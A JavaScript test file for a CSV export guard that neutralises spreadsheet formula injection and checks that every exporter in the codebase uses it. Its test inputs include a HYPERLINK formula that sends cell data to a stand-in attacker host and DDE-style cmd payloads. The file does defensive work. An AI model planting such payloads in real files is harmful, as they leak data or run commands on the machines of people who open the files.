/* Every CSV the portal writes goes through the spreadsheet guard
 * (src/lib/csv-download.ts).
 *
 * A spreadsheet runs a cell that begins with =, +, - or @ as a formula. A
 * formula in a file somebody was sent can read the rest of the sheet or reach
 * out to another machine, and the values in these files are typed by
 * customers, callers and colleagues: a name, a label, a note, a campaign's
 * title. Two exports had the guard; a dozen did not, and two had an older rule
 * that a leading space or a full-width sign walked past.
 *
 * Two halves:
 *   1. the rule itself;
 *   2. a walk over src/ that finds every file that writes CSV and fails if one
 *      does not go through the guard - so the next export cannot be written
 *      without it.
 *
 * Run from the repository root by the core gate, against a fresh bundle.
 */
const fs = require('node:fs');
const path = require('node:path');
const { csvSafeCell, csvGuarded, csvCellText, csvQuoted, csvText, csvValue, csvFileText, csvIsPlainSignedValue, CSV_BOM } = require('./csv-download.build.cjs');

let passed = 0;
let failed = 0;
const is = (name, actual, expected) => {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed += 1; return; }
  failed += 1;
  console.error(`FAIL ${name}\n  expected ${JSON.stringify(expected)}\n  actual   ${JSON.stringify(actual)}`);
};

/* ---- the rule --------------------------------------------------------------- */
/* A cell a spreadsheet would run: it begins (behind any white space) with a
   formula character, and is not just a signed figure or a phone number. */
const harmless = (cell) => /^[+-]\d+(\.\d+)?$/.test(cell) || /^\+\d([\d ]*\d)?$/.test(cell);
const runs = (cell) => typeof cell === 'string' && /^\s*[=+\-@＝＋－＠]/.test(cell) && !harmless(cell);

for (const formula of ['=1+1', '-2+3', '@SUM(A1)', '=HYPERLINK("https://evil.invalid/?"&A1,"Open")', '=cmd|\' /C calc\'!A0', '+1+cmd|\' /C calc\'!A0']) {
  is(`${JSON.stringify(formula)} is written as text`, csvSafeCell(formula), `'${formula}`);
}

/* TWO KINDS OF CELL THAT BEGIN WITH A SIGN AND ARE LEFT ALONE. They cannot call
   anything, and the apostrophe does harm: it shows in the spreadsheet and it
   breaks the file when it is imported again. */
for (const figure of ['-12.50', '+5', '-1', '+0.007', '-1000000', '+16146359495', '+44 20 7946 0000', '+1 614 635 9495', '+1']) {
  is(`${JSON.stringify(figure)} is only a figure or a phone number: written as it is`, [csvSafeCell(figure), csvIsPlainSignedValue(figure)], [figure, true]);
}
/* ...and "only" is exact. A sign followed by anything that is not a plain
   number is guarded like everything else. */
for (const not of ['-2+3', '+1+1', '-5%', '+5%', '-1e5', '+1 (614) 635-9495', '+1-614-635-9495', '-12,500.00', '-.5', '+', '-', '--1', '+-1', '-1.', '+1.2.3', '-12.50 ', ' -12.50', '+1614 ', '+ 1614', '-1 2', '+1614x', '-1;2', '+1\n2', '＋5', '－12.50', '+16146359495=1']) {
  is(`${JSON.stringify(not)} is not: it is written as text`, [csvSafeCell(not), csvIsPlainSignedValue(not)], [`'${not}`, false]);
}
/* What the older rule in two exports walked past. */
is('a formula behind a space', csvSafeCell(' =1+1'), "' =1+1");
is('behind several, and a tab', csvSafeCell('  \t=1+1'), "'  \t=1+1");
is('behind a LINE FEED', csvSafeCell('\n=1+1'), "'\n=1+1");
is('behind a carriage return and a line feed', csvSafeCell('\r\n@SUM(A1)'), "'\r\n@SUM(A1)");
is('behind a non-breaking space', csvSafeCell(' =1+1'), "' =1+1");
is('behind a control character', csvSafeCell('\u0001=1+1'), "'\u0001=1+1");
is('the full-width signs', ['＝1+1', '＋1', '－1', '＠SUM(A1)'].map(csvSafeCell), ["'＝1+1", "'＋1", "'－1", "'＠SUM(A1)"]);
is('a cell that begins with a tab, a return or a line feed, whatever follows', ['\tAda', '\rAda', '\nAda'].map(csvSafeCell), ["'\tAda", "'\rAda", "'\nAda"]);
/* What must be left alone. */
is('ordinary text', ['Ada Lovelace', 'a=b', '1+1', 'e-mail', 'x@example.invalid', '', ' leading space', '2026-10-02', '(212) 555-0100'].map(csvSafeCell), ['Ada Lovelace', 'a=b', '1+1', 'e-mail', 'x@example.invalid', '', ' leading space', '2026-10-02', '(212) 555-0100']);
is('a real number stays a number, negative or not', [csvSafeCell(-1.5), csvSafeCell(0), csvSafeCell(42), typeof csvSafeCell(-1.5)], [-1.5, 0, 42, 'number']);
is('a figure that arrives as text and is only a figure is left alone too', [csvSafeCell('-1.5'), csvSafeCell('42'), csvSafeCell('1.5')], ['-1.5', '42', '1.5']);
is('nothing is nothing', [csvSafeCell(null), csvSafeCell(undefined), csvSafeCell(true)], [null, undefined, true]);
is('guarding twice changes nothing more', csvSafeCell(csvSafeCell('=1+1')), "'=1+1");

is('any value as guarded text', [csvGuarded('=1'), csvGuarded(-2.5), csvGuarded(null), csvGuarded(undefined), csvGuarded(false), csvGuarded('plain'), csvGuarded({ toString: () => '@x' })], ["'=1", '-2.5', '', '', 'false', 'plain', "'@x"]);
is('quoted only where it has to be', [csvCellText('=a,b'), csvCellText('Ada'), csvCellText(-3), csvCellText('say "hi"')], ['"\'=a,b"', 'Ada', '-3', '"say ""hi"""']);
is('always quoted, for the writers that quote every cell', [csvQuoted('+44'), csvQuoted('+44x'), csvQuoted('Ada "the first"'), csvQuoted(7), csvQuoted(null)], ['"+44"', '"\'+44x"', '"Ada ""the first"""', '"7"', '""']);

/* The shared writer guards every cell, so everything that uses it is covered. */
{
  const text = csvText(['Name', 'Note', 'Balance'], [['=HYPERLINK("x")', ' @SUM(1)', -12.5], ['Ada, Countess', 'fine', 3]]);
  is('the shared writer guards each cell and leaves a figure a figure', text, 'Name,Note,Balance\n"\'=HYPERLINK(""x"")",\' @SUM(1),-12.5\n"Ada, Countess",fine,3');
  is('no cell it writes is one a spreadsheet would run', text.split('\n').slice(1).flatMap((line) => line.split(',')).filter((cell) => runs(cell.replace(/^"/, ''))), []);
  is('the file is the same text behind the byte-order mark', csvFileText(['a'], [['=b']]), `${CSV_BOM}a\n'=b`);
  is('quoting itself is unchanged', [csvValue('plain'), csvValue('a,b'), csvValue(0)], ['plain', '"a,b"', '0']);
}

/* ---- the round trip ---------------------------------------------------------- */
/* Thirty-three cells written by the shared writer and read back by a CSV
   reader: commas, quotes, CR and LF inside a cell, formulas - plain, behind
   white space, in full-width signs - and the two kinds that are left alone.
   Every cell must come back as exactly what went in, or as that with ONE
   apostrophe in front where a spreadsheet would have run it; and nothing that
   comes back may be something a spreadsheet would run. */
{
  /* RFC 4180: quoted cells, doubled quotes, line breaks inside quotes. */
  const parse = (text) => {
    const table = [[]];
    let cell = '';
    let quoted = false;
    for (let i = 0; i < text.length; i += 1) {
      const ch = text[i];
      if (quoted) {
        if (ch === '"' && text[i + 1] === '"') { cell += '"'; i += 1; }
        else if (ch === '"') quoted = false;
        else cell += ch;
      } else if (ch === '"') quoted = true;
      else if (ch === ',') { table[table.length - 1].push(cell); cell = ''; }
      else if (ch === '\n') { table[table.length - 1].push(cell); cell = ''; table.push([]); }
      else cell += ch;
    }
    table[table.length - 1].push(cell);
    return table;
  };

  const KEPT = [
    'Ada Lovelace', 'Lovelace, Ada', 'Ada "the first" Lovelace', 'line one\nline two', 'line one\r\nline two', 'a,"b",\nc',
    '', ' padded ', 'x@example.invalid', 'a=b', '1+1', '2026-10-02',
    '-12.50', '+5', '+16146359495', '+44 20 7946 0000', '42',
  ];
  const GUARDED = [
    '=1+1', '+1+1', '-2+3', '@SUM(A1:A9)', '=HYPERLINK("https://evil.invalid/?"&A1,"Open, please")',
    ' =1+1', '\t=1+1', '\n=1+1', '\r\n@SUM(A1)', ' =1+1', '  -2+3',
    '＝1+1', '＋1+1', '－2+3', '＠SUM(A1)', '+1 (614) 635-9495',
  ];
  const cells = [...KEPT, ...GUARDED];
  is('thirty-three cells', cells.length, 33);

  /* One row of all of them, and one cell a row, so a cell cannot hide behind a neighbour. */
  const head = cells.map((_, i) => `c${i + 1}`);
  const back = parse(csvText(head, [cells, ...cells.map((cell) => [cell])]));
  is('the row count survives line breaks inside cells', back.length, 2 + cells.length);
  is('the head comes back as written', back[0], head);
  const expected = [...KEPT, ...GUARDED.map((cell) => `'${cell}`)];
  is('every cell comes back as it went in, or with one apostrophe where it would have been run', back[1], expected);
  is('and the same, one cell a row', back.slice(2).map((row) => row[0]), expected);
  is('nothing that comes back is something a spreadsheet would run', back.slice(1).flat().filter(runs), []);
  is('what was kept is kept exactly: no apostrophe on a name, a figure or a phone number', back[1].slice(0, KEPT.length).filter((cell, i) => cell !== KEPT[i]), []);
  /* Imported again and exported again, the file does not grow apostrophes. */
  const again = parse(csvText(head, [back[1]]));
  is('a second trip changes nothing', again[1], back[1]);
  /* The same through the writers that quote every cell. */
  const quotedBack = parse(cells.map((cell) => csvQuoted(cell)).join(','));
  is('the always-quoted writer round-trips the same way', quotedBack[0], expected);
  /* Real numbers are never touched. */
  is('figures as numbers come back as the same figures', parse(csvText(['n'], [[-12.5], [0], [3]])).slice(1).map((row) => row[0]), ['-12.5', '0', '3']);
}

/* ---- the walk --------------------------------------------------------------- */
const root = process.cwd();
const files = [];
const walk = (dir) => {
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) walk(full);
    else if (/\.(ts|tsx)$/.test(entry.name) && !/\.test\.tsx?$/.test(entry.name)) files.push(full);
  }
};
walk(path.join(root, 'src'));

/* A file BUILDS CSV when it joins cells with a comma and says "csv" somewhere;
   it WRITES one when it makes a Blob or a File of type text/csv. */
const builds = (text) => /\.join\(\s*(['"`]),\1\s*\)/.test(text) && /csv/i.test(text);
const writes = (text) => /new (?:Blob|File)\([\s\S]{0,400}?text\/csv/.test(text) || /fileType:\s*['"]text\/csv/.test(text);
/* It is GUARDED when it calls the guard, or builds its text with the shared writer. */
/* (Importing it is not using it: the import lines are not counted.) */
const withoutImports = (text) => text.replace(/^import[\s\S]*?from ['"][^'"]+['"];?$/gm, '');
const guarded = (text) =>
  /\bcsv(?:SafeCell|Guarded|CellText|Quoted)\b/.test(withoutImports(text)) ||
  (/from ['"](?:@\/lib|\.)\/csv-download['"]/.test(text) && /\b(?:csvText|csvFileText|downloadCsv)\(/.test(withoutImports(text)));

/* What is not a file a person opens in a spreadsheet, and why. Each entry must
   still be there and still write CSV, or this list has gone stale. */
const EXEMPT = {
  'src/lib/typed-people.ts': 'the list typed into the contact import, sent to the server as an upload - prefixing a cell would change the name that is saved',
  'src/pages/admin-settings/people/add-users/add-user-info/index.tsx': 'the people-import template: a constant written in the source',
  'src/pages/admin-settings/people/desk-phones/bulk-add.tsx': 'the desk-phone import template: a constant written in the source',
  'src/pages/auto-dialer/dnc/uploadDnc.tsx': 'the do-not-call sample file: a constant written in the source',
  'src/pages/leads/add-group-lead-modal/index.tsx': 'the lead and contact sample files: constants written in the source',
  'src/pages/leads/upload-contacts.tsx/index.tsx': 'the lead and contact sample files: constants written in the source',
  'src/pages/leads/export-contacts.tsx/index.tsx': 'the file is made by the server and saved as it arrives',
};

const sources = files.map((file) => ({ file: path.relative(root, file).split(path.sep).join('/'), text: fs.readFileSync(file, 'utf8') }));
const byFile = new Map(sources.map((source) => [source.file, source]));

/* The modules whose CSV text is guarded where it is built. */
const guardedBuilders = sources.filter((source) => builds(source.text) && guarded(source.text)).map((source) => source.file.replace(/\.tsx?$/, ''));
const importsGuardedBuilder = (source) => {
  const dir = path.posix.dirname(source.file);
  for (const match of source.text.matchAll(/from ['"]([^'"]+)['"]/g)) {
    const spec = match[1];
    const resolved = spec.startsWith('@/') ? `src/${spec.slice(2)}` : spec.startsWith('.') ? path.posix.normalize(path.posix.join(dir, spec)) : '';
    if (resolved && (guardedBuilders.includes(resolved) || guardedBuilders.includes(`${resolved}/index`))) return true;
  }
  return false;
};

const unguarded = [];
for (const source of sources) {
  if (EXEMPT[source.file]) continue;
  if (builds(source.text) && !guarded(source.text)) unguarded.push(`${source.file}: builds CSV rows without the guard`);
  else if (writes(source.text) && !builds(source.text) && !guarded(source.text) && !importsGuardedBuilder(source)) unguarded.push(`${source.file}: writes a CSV file whose text does not come from a guarded writer`);
}
is(`every CSV writer under src/ goes through the guard (${sources.filter((source) => builds(source.text) || writes(source.text)).length} writers found)`, unguarded, []);

const stale = Object.keys(EXEMPT).filter((file) => !byFile.has(file) || !(builds(byFile.get(file).text) || writes(byFile.get(file).text)));
is('every exemption is still a file that writes CSV', stale, []);
is('every exemption says why', Object.values(EXEMPT).every((why) => why.length > 20), true);
is('the walk found the writers it is for', ['src/lib/csv-download', 'src/lib/change-log', 'src/lib/contact-blocking', 'src/lib/destination-rates', 'src/lib/user-roster-export', 'src/lib/fax-ledger'].filter((name) => !guardedBuilders.includes(name)), []);

/* Its control: a writer without the guard is caught, in both shapes. */
{
  const planted = "export const toCsv = (rows) => rows.map((row) => row.map((cell) => `\"${cell}\"`).join(',')).join('\\n'); // csv";
  const blobOnly = "const blob = new Blob([somethingFrom(elsewhere)], { type: 'text/csv;charset=utf-8;' });";
  is('the control: hand-built rows without the guard are found', [builds(planted), guarded(planted)], [true, false]);
  is('the control: a CSV file from an unguarded source is found', [writes(blobOnly), builds(blobOnly), guarded(blobOnly), importsGuardedBuilder({ file: 'src/pages/x.tsx', text: blobOnly })], [true, false, false, false]);
  is('the control: the same rows with the guard pass', guarded(`${planted}\nconst cell = (v) => csvQuoted(v);`), true);
  is('the control: importing the shared file without using its writer is not enough', guarded("import { CSV_BOM } from '@/lib/csv-download';\nconst x = rows.join(',');"), false);
  is('the control: nor is importing the guard without using it', guarded("import { csvQuoted } from '@/lib/csv-download';\nconst x = rows.join(',');"), false);
  is('the control: the guard handed to map() counts as used', guarded("import { csvCellText } from '@/lib/csv-download';\nconst x = rows.map(csvCellText).join(',');"), true);
}

console.log(`csv-guard: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);
